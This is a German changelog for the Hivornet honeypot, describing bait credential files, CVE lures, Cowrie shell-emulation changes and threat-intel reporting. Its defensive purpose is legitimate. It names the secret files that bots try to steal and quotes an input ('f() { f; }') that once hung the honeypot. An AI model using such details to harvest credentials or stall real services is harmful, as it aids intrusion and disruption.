# Changelog

Format nach [Keep a Changelog](https://keepachangelog.com/de/1.1.0/), Versionen nach [Semantic Versioning](https://semver.org/lang/de/).

## [1.0.0-beta.1] – 2026-12-30

**Update:** Raspberry Pi per Knopf. Docker: `./update.sh`, danach `sudo sh tools/firewall.sh`. Daten, Konten und Einstellungen bleiben erhalten. Weitere Sensoren bitte ebenfalls aktualisieren, sonst liefern sie noch die alten Köderdateien ohne Verfolgung. Beim ersten Start legt der Hive zwei Indizes an; bei großen Datenbanken ist die Oberfläche dabei kurz nicht erreichbar. Die Anpassungen an Cowrie (Shell-Prüfung, Persona, Antworten vom Sprachmodell) gibt es weiterhin nur auf dem Raspberry Pi; im Docker-Betrieb läuft das unveränderte Cowrie-Image.

### Neu
- **Gestohlene Köder:** Der Web-Honeypot gibt Bots, was sie suchen: `.env`, `wp-config.php.bak`, `.git/config`, `.aws/credentials`, SSH-Schlüssel und `docker-compose.yml` mit erfundenen Zugangsdaten, bei jedem Abruf andere. Tauchen sie später an irgendeinem Dienst auf, zeigt die neue Seite **Gestohlene Köder**, wer sie wann gestohlen und wer sie wann benutzt hat, und Hivornet meldet es. Dazu `/backup/` mit 7 bis 12 Sekunden Wartezeit je Ordner, Datensicherungen, deren Herunterladen nie fertig wird, und eine Verwaltungsseite unter `/admin`, die nur gestohlene Passwörter annimmt.
- **Sieben Sprachen:** Oberfläche, Benachrichtigungen und Berichte gibt es auf Deutsch, Englisch, Chinesisch, Hindi, Spanisch, Arabisch (von rechts nach links) und Französisch.
- **Einrichtung und Rundgang:** Beim ersten Start führt die Oberfläche durch Sprache, Passwort und Standort. Danach zeigt ein Rundgang das Wichtigste; die neue Seite **Hilfe** nennt die ersten Schritte mit ihrem Stand und erklärt Begriffe.
- **Zweiter Faktor (TOTP)** mit QR-Code und Notfallcodes unter Einstellungen → Zugang und Sicherheit.
- **Benachrichtigung per E-Mail** (STARTTLS oder TLS).
- **Köder für Next.js** (React2Shell, CVE-2025-55182) und **KI-Anwendungen** (Langflow, ComfyUI, LiteLLM, n8n und MCP-Server): zeichnen den eingeschleusten Code auf, ohne ihn auszuführen.
- **Neuer Dienst MongoDB** (zunächst aus): spielt eine offene Datenbank vor und erkennt Erpressernotizen und MongoBleed (CVE-2025-14847).

### Geändert
- **Weltkarte im Standard-Aussehen:** Länder sind gefüllt und haben Grenzen. Aus reinen Punkten waren sie kaum zu erkennen.
- **Schneller bei großen Datenbanken:** Die Seite **Erkenntnisse** brauchte bei einer Million Ereignissen auf dem Raspberry Pi bis zu einer Minute. Ihre Abfragen sind jetzt um ein Vielfaches schneller, und „Erstmals gesehen“ lädt nach. Schneller sind auch Sitzungen, System, Tarpit und der Verlauf auf dem Dashboard. Während der Hive seine Wochenübersicht erneuert, bleibt die vorige sichtbar. Zeiträume über sieben Tage rechnet er im Hintergrund zu Ende, und die Seite wartet darauf, statt mit einem Fehler abzubrechen.
- **Glaubwürdigerer Honeypot:** Redis merkt sich Schlüssel, Ablaufzeiten und Datenbanken der Sitzung, die Telnet-Shell ihre Dateien. Hostname, Zertifikat und Anlagennamen unterscheiden sich je Installation.
- **Installation:** `install.sh` gibt dem SSH-Honeypot einen eigenen Hostnamen und richtet die Netzsperre auf Wunsch als Systemdienst ein, sodass sie Neustarts übersteht.

### Behoben
- Die Seite einer IP brach mit „Cannot read properties of null (reading 'length')“ ab, wenn die Datenbank zu lange brauchte. Sie zeigt jetzt, was da ist, und sagt, dass etwas fehlt.
- Auf der Seite Erkenntnisse liefen lange Befehle ohne Leerzeichen aus ihrer Karte und machten die ganze Seite breiter.
- Köder-Zugangsdaten eines Sensors mit eigenem Token wurden im Hive nie als benutzt erkannt.
- Die nachgespielte Keycloak-Verwaltung antwortete immer mit „Realm does not exist“.
- `update.sh` brach nach `git checkout <Version>` ab; das beschriebene Zurückrollen geht jetzt.
- Das Update auf dem Raspberry Pi konnte bei voller Speicherkarte Erfolg melden, ohne das Programm zu tauschen. Es legt nun alles bereit, bevor es Dienste anhält, und prüft danach beide Dienste.
- Die Dauer von SSH- und Telnet-Sitzungen und ihren Mitschnitten stand immer auf 0, weil Cowrie sie unter einem anderen Feldnamen schreibt. Bereits gespeicherte Ereignisse bleiben bei 0.

### Sicherheit
- **Cowrie 3.1.14** (bisher 3.1.6) mit vielen neuen Grenzen gegen Überlastung: Rechenzeit und Textmenge je Verbindung, entpackte SSH-Pakete, SFTP und Hänger in Befehlen wie `cut`. Auf dem Raspberry Pi gelten zusätzlich weiter höchstens 50.000 Schritte je Eingabezeile. Bestehende Pis wechseln nach dem Update im Hintergrund (braucht Internet und einige Minuten); bis dahin und bei einem Fehler läuft die bisherige Version weiter. **System** zeigt die installierte Cowrie-Version, den Stand der Aktualisierung und bei einem Fehler den Grund.
- Zwei weitere Prüfungen des gesamten Projekts (Sicherheit und Plausibilität). Enger begrenzt sind unter anderem der Aufwand je Anfrage beim IIS-Köder, Verbindungen je IPv6-Netz, gleichzeitig festgehaltene Verbindungen und Ereignisse mit gefälschtem UDP-Absender.
- Prüfsummen der Docker-Images sind signiert, Werkzeuge und Python-Pakete für den Bau auf feste Versionen gesetzt.
- Aktualisiert: `golang.org/x/crypto` 0.62.0, `modernc.org/sqlite` 1.64.0.

## [0.9.9-beta] – 2026-12-12

**Update:** Raspberry Pi per Knopf (Kanal Vorabversionen). Docker: `./update.sh`. Browser ohne eigene Theme-Wahl zeigen danach das neue Standard-Aussehen; wer vorher „Standard“ gewählt hatte, bekommt es ebenfalls. Die übrigen Themes bleiben wählbar.

### Neu
- **Neues Standard-Aussehen in der Designsprache Rasterglas**, unserer eigenen, programmübergreifenden Gestaltung für ein einheitliches Erlebnis über alle Systeme hinweg: matte Flächen auf einem geprägten Punktraster, das den Zustand des Hives zeigt (orange, solange der Hive warnt oder der Live-Strom getrennt ist), Weltkarte aus Punkten, Kopfleiste mit „Mehr“ für Bereiche, die nicht hineinpassen, auf dem Handy eine Leiste unten. Farbschema „Moos auf Schiefer“. Vollständige Personalisierung unter Einstellungen → Darstellung: Tag und Nacht, Akzent, Grundton, Farbigkeit, Helligkeit, Hintergrundbilder (auch eigene) mit Wechsel, Abdunkeln und Weichzeichnen, Bewegung im Hintergrund, Lichtfelder, Motiv, Tiefe, Ecken, Dichte, Animationen. Bewegungen nach dem Konzept: Punktblende beim Seitenwechsel (die neue Seite wird kurz vorbereitet), Auftritt der Kacheln, gleitendes Glas in Auswahlleisten, umlaufende Kennzahlen, Ladeanzeige aus Punkten; bei „Animationen aus“ steht alles still. Das frühere Aussehen ist nicht mehr wählbar und bleibt nur Rückfall, falls ein Theme nicht lädt.
- **Anmeldeseite gestalten (Admins):** eigenes Aussehen für alle, die sich anmelden, mit derselben Personalisierung, dazu Position des Formulars, Titel und Satz; eigene Hintergrundbilder liegen auf dem Hive.
- **Einmalanmeldung über OIDC** (Authentik, Keycloak, Pocket ID …) unter Einstellungen → Zugang und Sicherheit: Authorization Code Flow mit PKCE, Prüfung des ID-Tokens ohne fremde Bibliotheken, Zuordnung nur über die feste Kennung des Anbieters (nie über den Namen), auf Wunsch automatisches Anlegen und Admin-Gruppe. Verknüpfen des eigenen Kontos nur mit Passwort, Admins können Verknüpfungen lösen. Siehe `docs/OIDC.md`.
- **Köder für Microsoft IIS (NemesIIS, CVE-2026-142748)** mit CVE-2026-105519 und der Vorstufe von CVE-2026-145705: Der Web-Honeypot antwortet auf ASP.NET- und IIS-Pfade wie ein ungepatchter IIS 10 mit ASP.NET 4.8, Prüfanfragen bekommen die „verwundbare“ Antwort, eingeschleuster Code, Befehle, Downloads und abgelegte Webshells werden aufgezeichnet und im Hive den CVEs zugeordnet. Neue Köder-Auswahl „Nur Microsoft IIS (ganzer Webserver)“. Siehe `docs/IIS.md`.

### Geändert
- **Meldungen an AbuseIPDB** sind ein ausführlicher Bericht (bis 1.000 Zeichen, nach Wichtigkeit gefüllt): Zeitraum in UTC, Dienste, Lücken, Anmeldeversuche mit Benutzernamen, Befehle, Nachlade-Adressen (entschärft als `hxxp://`), Mining, Muster, Anfragen, Client und Fingerabdrücke, Tarpit, Ports, ATT&CK. Passwörter, eigene Adressen und Hostnamen bleiben draußen.
- **MalwareBazaar** bekommt statt eines festen Satzes den Zusammenhang der Datei: Adresse, Zeitraum, Zahl der Ereignisse und Quellen, Dienste, Befehl zum Nachladen und Dateiart; Dienste zusätzlich als Stichwort.
- **Rückfragen** (Löschen, Verlassen mit ungespeicherten Änderungen, Update …) sind Dialoge mit Knöpfen, die sagen, was passiert, statt des Browser-Fensters; der sichere Knopf ist vorausgewählt.
- Platzhalter der Suche auf der Seite Angriffe und des IP-Felds unter System sind kürzer; das vollständige Beispiel steht im Tooltip.

## [0.9.8-beta] – 2026-12-04

**Update:** Raspberry Pi per Knopf (Kanal Vorabversionen); das Update trägt die neuen Cowrie-Anpassungen ohne neues Image nach. Docker: `./update.sh`. Die neuen Dienste sind zunächst aus; wer sie einschaltet, gibt ihre Ports im Router frei (Docker: Variablen `PORT_…` in `.env`, Vorgaben in `.env.example`).

### Neu
- **Neue Dienste (zunächst aus, unter Einstellungen → Ports und Modi einschaltbar):** offener Proxy (HTTP-Proxy und SOCKS 4/4a/5 auf 1080 und 3128; zeichnet Ziel, Zugangsdaten und den Anfang des getunnelten Verkehrs auf, leitet nie weiter), POP3 (110) und IMAP (143) im Stil von Dovecot, Microsoft SQL Server (1433, Passwort aus LOGIN7 lesbar), Modbus/TCP (502) als Schneider Modicon M340 und Siemens S7 (102) als CPU 315-2 PN/DP. Über UDP, nur aufzeichnen und nie antworten: NTP (123), SSDP (1900), memcached (11211) und CLDAP (389) mit Erkennung von Reflexions-Scans. IPs, die nur über UDP kamen, werden weiterhin nie gemeldet und nicht in die Blockliste übernommen.
- **Export für MISP und STIX 2.1** auf der Seite Funde (`/api/export/misp`, `/api/export/stix`) mit Zeitraum, Mindeststufe, Obergrenze und TLP. Der bisherige STIX-Export ist ersetzt: stabile IDs (UUIDv5), dieselben Ausschlüsse wie die Blockliste, keine eigene Abfrage über alle Ereignisse mehr. Der Knopf „STIX“ auf der Seite Ereignisse liefert dadurch nur noch Angreifer ab Stufe „Versuche“ und höchstens 1.000 Einträge je Art.
- **VNC-Desktop:** zwei neue Modi für VNC. **Desktop** nimmt jedes VNC-Passwort an und zeigt einen nachgebauten Linux-Desktop im Ubuntu-Stil mit Terminal, Dateimanager, Einstellungen, Browser, Papierkorb, Software-Updater und Bildbetrachter voller Memes. Dahinter läuft nichts; Klicks, Terminal-Eingaben und die Zwischenablage erscheinen in der Fallakte (neuer Ereignistyp „Klick“), `passwords_FINAL_v3.txt` enthält die Köder-Zugangsdaten. **Desktop-Tarpit** zeigt denselben Desktop, aber jedes Bild kommt nur in schmalen Streifen im Takt des Tarpits an.
- Eigene Memes und Hintergrundbilder in `honeypot/vncdesk/memes/` und `honeypot/vncdesk/hintergrund/` (jede Sitzung bekommt zufällig einen der Hintergründe), mitgeliefert sind 14 Memes und 4 Hintergründe. Vorschau im Browser mit `go run ./cmd/vncpreview`.
- Fingerabdrücke von Modbus und S7 (Ablauf der ersten Anfragen) erscheinen in der Fallakte.

### Geändert
- **Cowrie besteht die Shell-Prüfung von Bots:** `! befehl` kehrt den Exit-Status um, statt „!: command not found“ zu melden, und `/usr/bin/sh`, `/usr/bin/bash`, `dash`, `/bin/dash`, `/usr/bin/uname` und weitere laufen wie sh und uname, statt „Exec format error“ zu melden. Neu sind return, shift, local, command -v, type, hash und sort; which zeigt wie auf Debian nur den ersten Treffer. Shell-Funktionen sind auf 1000 Ebenen begrenzt (`f() { f; }` hielt Cowrie bisher an). Läuft die Shell als sh oder dash, meldet Cowrie Fehler wie dash („sh: 1: x: not found“). `sh -c 'skript' name a b` setzt `$0` und `$1 …`, `env … BEFEHL` führt den Befehl aus, `local` gilt je Funktionsaufruf, `type` zeigt Funktionskörper, und `return` wirkt auch in `$(…)` innerhalb einer Funktion. Programme des Systems ohne eigenen Befehl laufen still statt mit „Exec format error“, `seq` ist neu, und jede Eingabezeile endet nach höchstens 50.000 Schritten, damit verschachtelte Schleifen Cowrie nicht anhalten. Ein Update über die UI trägt die Anpassungen auf fertigen Installationen nach.
- **Tarpit-Zeit eines Angriffs:** Bei mehreren festgehaltenen Verbindungen steht jetzt z. B. „44× festgehalten, zusammen 5 Std 34 Min“ (vorher nur die Summe, die bei gleichzeitigen Verbindungen länger war als der ganze Angriff); die längste einzelne Haltezeit im Tooltip. Auf der Angreiferseite heißt der Wert „Tarpit-Zeit (summiert)“.
- **Seite Angriffe:** Während die Liste lädt, steht bei „Aktiv“ „Lade …“ statt „Gerade niemand.“

## [0.9.7-beta.3] – 2026-11-30

**Update:** Raspberry Pi per Knopf (Kanal Vorabversionen). Docker: `./update.sh`.

### Behoben
- **Dashboard langsam, Seite Angriffe, „Gerade aktiv“, Funde und Top-Listen ohne Antwort, ständig „zu viele aufwendige Abfragen“** – die eigentliche Ursache hinter 0.9.7-beta.1 und beta.2: Der Zeitstreifen eines Angriffs (höchstens 400 Striche) blieb in einer Endlosschleife hängen, sobald ein Angriff 399 seltene Striche (Befehle, Mitschnitte, Downloads, KI-Antworten) und einen häufigen hatte, z. B. ein Telnet-Bot mit Hunderten Sitzungen aus Login, Befehl und Mitschnitt. Jeder Aufbau, der diesen Angriff enthielt, belegte danach bis zum Neustart einen CPU-Kern und einen der beiden Plätze für aufwendige Abfragen; der Schnappschuss der Angriffe wurde nie fertig, und der Pi rechnete mit zwei Kernen im Leerlauf. Kein Problem der Datenbank: SQLite antwortet auch unter dieser Last in Millisekunden. Jetzt genügt immer ein Durchgang zum Ausdünnen.

## [0.9.7-beta.2] – 2026-11-28

**Update:** Raspberry Pi per Knopf (Kanal Vorabversionen). Docker: `./update.sh`.

### Behoben
- **Seite Angriffe und Top-Listen blieben auf dem Pi dauerhaft bei „zu viele aufwendige Abfragen“** (0.9.7-beta.1 reichte nicht): Der Schnappschuss aller Angriffe der letzten sieben Tage prüft beim Aufbau jedes Ereignis gegen alle Regeln. Bei rund 40.000 Ereignissen am Tag brauchte das auf einem Pi 3 länger als die bisherige Frist von 5 Minuten. Der Aufbau wurde abgebrochen und neu begonnen, belegte dabei dauerhaft einen CPU-Kern und einen der beiden Plätze für aufwendige Abfragen. Er darf jetzt bis zu 30 Minuten laufen und wird danach wie bisher nur noch schrittweise ergänzt.
- **Top-Listen ohne Dauer-Brute-Force** warteten mit belegtem Rechenplatz auf diesen Schnappschuss; zwei davon blockierten alle Top-Listen des Dashboards. Fehlt er, warten sie jetzt höchstens 2 Sekunden und ziehen bis zu seiner Fertigstellung nur die verdichteten Versuche ab.

### Neu
- **System → Hive → „Angriffe (7 Tage)“** zeigt, ob der Schnappschuss fertig ist, wie lange sein Aufbau dauerte, seit wann er gerade aufgebaut wird und wie oft er abgebrochen wurde.

## [0.9.7-beta.1] – 2026-11-28

**Update:** Raspberry Pi per Knopf (Kanal Vorabversionen). Docker: `./update.sh`.

### Behoben
- **Nach Neustarts nur noch „zu viele aufwendige Abfragen gleichzeitig“:** Auf einem Pi 3 mit langer Aufbewahrung brauchten Top-Listen und der Schnappschuss der Angriffe nach einem Neustart länger als die 20 Sekunden einer Anfrage. Sie wurden abgebrochen und verworfen, jede weitere Anfrage begann von vorn, und das Dashboard kam nicht mehr heraus. Die Seite Angriffe hing dabei minutenlang ohne Antwort. Beides wird jetzt im Hintergrund fertig gerechnet und abgelegt, auch wenn die Anfrage schon aufgegeben hat. Wartende Anfragen bekommen nach höchstens 20 Sekunden eine Antwort.

## [0.9.7-beta] – 2026-11-26

**Update:** Raspberry Pi per Knopf; der Updater schaltet den Timer der Cowrie-Installation ab, wenn Cowrie fertig ist. Docker: `./update.sh`.

### Neu
- **Themes.** Unter Einstellungen → Darstellung lässt sich je Browser ein Theme wählen, das nicht nur die Farben, sondern auch Navigation und Übersicht ändert. Alle anderen Seiten bleiben funktionsgleich und passen sich an.
  - **Weltlage:** Die Weltkarte füllt die Übersicht, darüber schweben Bereiche mit Kennzahlen, Live-Ticker, Stufenverlauf, Top-Ländern, Top-Angreifern und Funden – andocken, einklappen, ausblenden. Navigation als Leiste unten, Suche mit Strg+K; die übrigen Seiten erscheinen als Panel über einer ruhigen Karte. Klick auf ein Land in der Karte zeigt dessen Angriffe.
  - **Leitstand:** dunkles Lagezentrum für den Wandmonitor – Icon-Leiste links, Übersicht als Raster ohne Scrollen mit Live-Ticker, Lagestufe in der Kopfzeile, Kiosk-Modus (Taste K).
  - **Terminal:** Textkonsole in Phosphor-Grün oder Bernstein – Befehlszeile (`/ip`, `/land`, `/stufe`, `/dienst`, `/fund`, `/zeit` …) auf die echten Seiten und Filter, Tasten wie bei htop, Textdiagramme und Live-Log, CRT-Effekt abschaltbar.
  - **Kacheln:** Übersicht aus Kacheln, die man ziehen, vergrößern und ausblenden kann; ein Klick öffnet die volle Seite; fünf Akzentfarben.
  - **Taschenformat:** fürs Handy – Tab-Leiste unten, Ampel der letzten 60 Minuten, „Seit deinem letzten Besuch“ als erste Karte, Karte als Vollbild mit Zoom; die übrigen Seiten werden handytauglich.
- **Bögen auf der Weltkarte:** Neue Angriffe zeichnen einen Bogen von der Herkunft zum eigenen Standort, der einige Minuten hell bleibt und dann verblasst. In Weltlage, Leitstand, Terminal, Kacheln und Taschenformat immer an, im Standard unter Einstellungen → Darstellung → „Karte im Dashboard“.
- **Einstellungen → Darstellung:** Farbmodus, Ansicht der Seite Angriffe und Theme stehen jetzt hier statt im Benutzermenü. Auch Konten mit Leserecht können den Bereich öffnen.
- **Programme in der Fallakte lesbar:** Für ELF-Dateien (auch MIPS, ARM, x86) zeigt der Reiter „Inhalt“ eine Übersicht (Prozessor, statisch/dynamisch, Segmente, Packer), lesbare Zeichenketten nach Art (Adressen, Befehle, Pfade, HTTP, Botnetz-Merkmale), mit XOR versteckte Mirai-Texte samt Schlüssel und eine Hex-Ansicht. „Mit KI erklären“ geht auch für Programme; an das Modell gehen nur Übersicht und Zeichenketten, nie die Datei. Rein statisch, die Datei wird nie ausgeführt.

### Geändert
- **Gleiche Klickwege in allen Themes:** Jede Kennzahl, Zeile und Kachel der Übersicht führt zum selben Tab wie im Standard (Verbindungen und Angreifer-IPs → Angriffe, Logins und Nachladen → Angriffe mit Filter, Login-Versuche und Web-Anfragen → Einzelne Ereignisse, Funde → Funde bzw. Fallakte, IP → Angreiferseite, Land und Dienst → Angriffe mit Filter). Im Standard sind jetzt auch Länder, Ports und Zugangsdaten der Übersicht anklickbar.
- **MalwareBazaar:** Die Antwort steht im Prüfprotokoll (gekürzt, ohne Schlüssel), Fehler sind verständlich benannt, hochgeladen wird mit sinnvollem Dateinamen (z. B. `s2.sh`). Nach einem Fehler gibt es bis zu drei Versuche (nach 1 und 4 Stunden); vorher schlägt der Hive nach, ob die Datei schon bekannt ist.
- **„Aktiv“ einheitlich:** „● läuft gerade“ heißt unter 60 Sekunden, „● aktiv“ unter 15 Minuten; Kopfzeile und Seite Angriffe zeigen dieselbe Zahl.
- **Analyse → Bekannte Lücken** zählt wie die Tabelle „Exploits nach Produkt“ Angriffe und nennt Probe oder Ausnutzung.
- **Dashboard:** Prozentvergleiche nur noch, wenn der Zeitraum davor genug Daten hat; sonst „neu“.

### Behoben
- **KI-Antworten der Shell enthielten ein wörtliches `\n`**, das auch Angreifer über Telnet und SSH zu sehen bekamen. Jetzt entmaskiert, auch für schon zwischengespeicherte Antworten; die Anweisung an das Modell verlangt echte Zeilenumbrüche.
- **Dashboard bei 7 und 30 Tagen langsam (4–5 s)**, und `/api/system` wartete mit: Top-Listen werden zwischengespeichert und im Hintergrund erneuert, die Brute-Force-Abzüge schrittweise nachgezählt.
- **Sitzungen ohne „Art“** bei Angriffen mit mehr als 50 Sitzungen; mit Filter fehlten sie ganz.
- **Erkenntnisse: „Erkunden → Angreifen“ doppelt**, Kennzahl „Arbeitsteilung“ zu hoch.
- **Funde:** Kennzahlen oben und Anbietertabelle zählten Verschiedenes; Gemeldetes stand zugleich als wartend da. Unter „Eingebettete Ziele“ standen Bruchstücke wie `http://}`; Adressen mit Shell-Variablen erscheinen jetzt als „Vorlage“.
- **Angreiferseite:** „200. Angriff“ bei mehr als 200 Angriffen; „Befehle“ zählte anders als die Karte; Ports von SSH fehlten.
- **Datum statt Uhrzeit** auf der Achse „Verlauf und Stufen“ und in Zeitspannen.
- **„Einzelne Ereignisse“ zeigte eigene LAN-Tests**; jetzt wie „Gebündelt“ ausgeblendet, mit Schalter „Eigene Tests zeigen“.
- **Einzahl und Mehrzahl** („1 Ereignisse“, „2 Datei“); leere Zugangsdaten erscheinen als „(leer)“.
- **Raspberry Pi:** Der Timer der Cowrie-Installation meldete jede Stunde „unmet condition“; er schaltet sich nach erfolgreicher Installation ab.

## [0.9.6-beta] – 2026-11-23

**Update:** Raspberry Pi per Knopf; die Speichergrenzen der Dienste gelten erst nach dem nächsten Neustart des Pi (der Hardware-Monitor sagt das an).

### Neu
- **Schutz gegen Hänger auf dem Raspberry Pi.** Nach dem Update auf 0.9.5 blieb ein Pi 3 stundenlang fast stehen (Neuzählung und Zwischenspeicher zugleich, Speichergrenzen wirkungslos, Auslagern auf die SD-Karte), und das Systemprotokoll lag nur im Arbeitsspeicher.
  - **Systemprotokoll bleibt auf der Karte** (höchstens 64 MB, 14 Tage, gebündelt geschrieben), damit sich nach einem Neustart nachlesen lässt, was war.
  - **Speichergrenzen der Dienste wirken:** Der Updater ergänzt `cgroup_enable=memory cgroup_memory=1` in `cmdline.txt` (Kopie als `.hivornet-alt`); ein zu großer Dienst wird neu gestartet, statt den Pi lahmzulegen. Wirksam nach dem nächsten Neustart.
  - **Hardware-Watchdog:** Bleibt das System stehen, startet der Pi nach 14 Sekunden selbst neu.
  - **Wenig Auslagern** (`vm.swappiness = 10`) und Neustart 10 Sekunden nach einem Kernel-Absturz.
  - **Startaufgaben gedrosselt:** Die Neuzählung nach einem Update macht kleine Pausen; die Zwischenspeicher für Analyse, Erkenntnisse und Funde warten, bis sie fertig ist.
- **Seite Angriffe (Lagebild): Weg zum Angreifer-Profil.** Jede Zeile hat „Profil →“, und die aufgeklappte Karte wieder die Schaltfläche „Angreifer-Profil und Bericht“.

### Behoben
- **DShield: Benutzer-IDs mit 10 Stellen** (heute üblich, z. B. 3000012345) wurden nicht erkannt: „Zugang prüfen“ meldete „nennt aber keine Benutzer-ID“, und von Hand eingetragen ließ sich die ID nicht speichern. Jetzt bis 12 Stellen.
- **Funde → KI-Antworten:** Lange Antworten standen mit wörtlichem `\n` in einer schmalen Zelle mit Scrollbalken. Jetzt drei Zeilen Vorschau, umgebrochen, ein Klick zeigt alles. Doppelt maskierte Zeilenumbrüche werden auch erkannt, wenn die Antwort schon einzelne echte Umbrüche enthält; so bekommen auch Angreifer keine wörtlichen `\n` mehr zu sehen.
- **Funde → Fallakte: „Angriffe suchen“ fand nichts.** Die Seite Angriffe öffnete mit dem zuletzt gewählten Zeitraum (oft 24 Stunden). Jetzt sucht der Link über alles Gespeicherte; bei der Herkunft einer Datei gibt es „Angriffe mit dieser Adresse“. Eingebettete Ziele aus einer Datei findet die Suche nur, wenn sie auch in Befehlen oder Adressen eines Angriffs vorkommen.

## [0.9.5-beta] – 2026-11-22

**Update:** Raspberry Pi per Knopf; der Updater trägt die neue Cowrie-Anpassung (HTTP-Zeilen nie als Login) nach. Docker: `./update.sh`.

### Neu
- **Tab „Funde“:** alles, was Angreifer nachladen wollten, was der Hive davon geholt hat und was an wen gemeldet wurde oder würde, an einer Stelle statt verteilt in den Einstellungen.
  - **Trichter** vom Befehl bis zur Meldung: Nachlade-Adressen → zulässig → geholt → Schadsoftware → an URLhaus → angenommen, jeweils mit den Ausfällen; ein Klick filtert das Fundbuch.
  - **Anbieter:** AbuseIPDB, URLhaus, MalwareBazaar, DShield und „Dateien sammeln“ mit Modus, angenommen, schon bekannt, Fehler, wartet, Probe, Kontingent, letztem Fehler und Verlauf über 7 Tage.
  - **Fundbuch** mit Reitern: Dateien, Nachlade-Adressen, Angreifer, Infrastruktur (Adressen, IPs, Mining-Pools und Wallets aus den Dateien), KI-Antworten an Angreifer und „Nicht geholt“ mit Grund; Suche und Filter.
  - **Fallakte** einer Datei: Inhalt (Skripte als Text mit markierten Adressen, nie ausgeführt), Einordnung, Muster und Merkmale; Herkunft und Nachlade-Stufen aus der Datei mit Stand je Adresse; eingebettete Ziele; Verknüpfungen zu Angreifern und weiteren Dateien vom selben Server; **Prüfprotokoll** mit dem gesendeten Wortlaut jeder Meldung (ohne Schlüssel) und der Antwort; gespeicherte Abfragen bei MalwareBazaar und URLhaus; Antworten des Sprachmodells an diese Angreifer.
  - Das Protokoll der Weitergabe speichert dafür jetzt, was gesendet wurde. Einträge von vorher haben keinen Wortlaut.
  - Schnell auch bei vielen Daten: Ein Zwischenspeicher merkt sich die Nachlade-Adressen der letzten 30 Tage und liest nur Neues nach (im Hintergrund alle 5 Minuten und beim Start); die Meldestände kommen mit einer Abfrage je Quelle. Gemessen mit 40.000 Befehlen: 30 Tage in etwa 60 ms statt 0,8–1,4 s, die Fallakte in etwa 50 ms (Desktop).
- **Verzögerung für Meldungen** (Einstellungen → Weitergabe und Meldungen → „Zeitpunkt der Meldungen“, Standard 15 Minuten, 0 bis 1440): AbuseIPDB, URLhaus, MalwareBazaar und DShield melden erst, wenn ein Angriff so lange ruhig ist. AbuseIPDB: Die IP war so lange still. URLhaus: Die Nachlade-Adresse wurde so lange nicht benutzt. MalwareBazaar: Die Datei wird weiter sofort geholt, aber erst danach nachgeschlagen und hochgeladen. DShield: nur Ereignisse, die mindestens so alt sind. Was wartet, steht bei jedem Dienst im neuen Reiter „Wartet“ mit „wartet bis …“.
- **DShield: „Zugang prüfen“.** Aus E-Mail-Adresse und API-Schlüssel ermittelt der Hive die numerische ISC-Benutzer-ID bei isc.sans.edu (wie das Installationsprogramm des DShield-Sensors) und trägt sie ein. Die Felder heißen jetzt „E-Mail-Adresse“, „API-Schlüssel“ und „Benutzer-ID“ und sagen, was hineingehört.
- **Reiter statt Aufklapplisten:** Protokolle, Quarantäne, „Nicht geholt“, Wartelisten und Erklärungen stehen am Fuß der Karten als Reiter mit Zähler (Fehler rot, Wartendes gelb). Ein Klick öffnet, ein zweiter schließt; der Inhalt wird erst beim Öffnen geladen. Gilt für die Einstellungen, die Angreiferseite („Alle Ereignisse einzeln“) und die Erkenntnisse.

- **Seite „Angriffe“ als Lagebild** (neuer Standard): oben der Verlauf des Zeitraums als Säulen nach Stufe (Ziehen oder Klick wählt einen Zeitabschnitt) und ein Stufen-Trichter („wie viele kamen wie weit“, Klick filtert, Strg+Klick wählt mehrere). Die Angriffe stehen als zweizeilige Zeilen mit Login, Befehlen bzw. Pfaden, Mustern und Zeitstreifen direkt sichtbar, etwa dreimal so viele je Bildschirm; ein Klick klappt die volle Karte wie bisher auf. „Gleiche Abläufe bündeln“ fasst Angriffe mit derselben Befehlsfolge zusammen („+22 gleiche · 17 IPs“). Rechts „Gerade aktiv“ als Liste und die häufigsten Werte im Zeitraum (Art, Muster, Dienste, Länder, Netzbetreiber, Zugangsdaten, Befehle, Nachlade-Hosts); ein Klick filtert über die Suchsprache, ein zweiter hebt den Filter auf.
- **Ansicht wählbar:** Im Benutzermenü (oben rechts) unter „Seite Angriffe“ mit kleiner Vorschau zwischen „Lagebild“ und „Klassisch“ (große Karten wie bisher) umschalten; gemerkt im Browser.
- `/api/attacks` kennt `from`/`to` (Zeitabschnitt) und `overview=1` (Verlauf, Stufen nach Filtern, Feldstatistik mit Suchbegriffen).
- **Gleiche Filter in allen drei Ansichten der Seite „Angriffe“:** Gebündelt, Sitzungen und Einzelne Ereignisse haben dieselbe Suche (Suchsprache), denselben Zeitraum und dieselben Stufen- und Dienst-Filter; beim Umschalten gelten sie weiter. Sitzungen und Ereignisse filtert der Hive über die passenden Angriffe (`aq`, `stufe`, `service` an `/api/sessions` und `/api/events`). Die Ereignisse behalten ihre eigenen Filter (Typ, Text, Land, Port) und den Export.
- **Sitzungsliste mit mehr Inhalt:** Stufe, vermutete Art und die getippten Befehle stehen direkt in der Zeile; vorher musste man jede Sitzung öffnen.

### Entfernt
- **Tab „Live-Karte“.** Er lief nicht zuverlässig; die Karte im Dashboard zeigt dieselben Linien der gerade aktiven Angreifer. Alte Lesezeichen auf `#/live` führen zum Dashboard.

### Behoben
- **Einstellungen ließen sich nicht verlassen, solange keine Zeitzone gespeichert war:** Der Vorschlag aus dem Browser galt als ungespeicherte Änderung, und jede andere Seite fragte erst nach. Jetzt ist er nur ein Angebot mit bereitem Speichern-Knopf.
- **DShield: Anmeldung schlug fehl.** In das Feld „Benutzernummer“ gehört die numerische ISC-Benutzer-ID, nicht der Anmeldename; das war nicht zu erkennen. Ablehnungen von DShield erklären jetzt, was falsch ist (mit der Antwort des Servers), und pausieren den Versand eine Stunde. Leerzeichen und Zeilenumbrüche am Rand eingefügter Schlüssel werden bei allen Schlüsseln entfernt (vorher: „dshield_key ist ungültig“).
- **Dateien sammeln: „Adresse nicht zulässig: Länge“.** Mit SFTP oder scp hochgeladene Dateien haben keine Nachlade-Adresse; die leere Adresse fiel durch die Längenprüfung und stand als übersprungen in der Liste. Jetzt werden sie gar nicht erst geprüft. Die Grenze für Adressen steigt von 1024 auf 2048 Zeichen (so weit speichert Cowrie sie), und der Grund heißt „leer“ bzw. „länger als 2048 Zeichen“. Die Sperren für Heimnetz, private und eigene Adressen bleiben unverändert.
